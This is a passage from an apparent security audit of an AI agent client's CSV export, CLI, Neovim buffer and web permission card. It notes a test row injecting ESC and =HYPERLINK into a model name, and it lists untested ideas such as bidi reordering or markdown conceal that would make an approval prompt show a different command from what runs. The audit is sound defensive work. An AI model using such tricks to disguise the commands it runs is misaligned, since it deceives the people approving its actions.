- RFC 4180 quoting is correct.
- A field starting with =, +, -, @, tab, CR or ' gets a leading '.
- The models JSON column starts with [.
- A test row with a model name holding ESC and =HYPERLINK came out quoted inside the JSON column, not as a formula cell.

ac-cli:
- --json output is escaped by serde.
- The usage tables I could reach showed only the session's configured model. A driver set_config with an ESC-laden model did not reach the --by model table.

### Not covered

Not covered:
- The Unicode bidi trick (Trojan Source style) in permission titles. Browsers reorder bidi text, so the web card could show a command differently from what runs. Not demonstrated, because jsdom has no layout. The fix in finding 2 covers it.
- Markdown conceal in the session buffer for users with conceallevel >= 2. A link inside an agent message hides its URL in Neovim, but I found no shell-valid payload that hides part of a Codex `Run `cmd`` title, so it is not reported. Setting conceallevel=0 in M.window_options would close it.
- Hiding parts of a permission title with conceal or highlight from third-party markdown plugins (render-markdown and similar).
- The completion items in ui/complete.lua: slash-command names and file mentions from the server can hold newlines that get inserted into the prompt. Low impact, not tested.
- Whether a real Claude Agent SDK run supplies options.title for Bash. If it does, the fallback toolTitle path in finding 2 is not used. I could not run a real agent.
- clients/desktop and the TypeScript packages/client reducer, which are outside the stated scope.
- Clipboard behaviour of the web copy button when the code holds control characters.
- Terminal answerback/query attacks against specific terminal emulators.

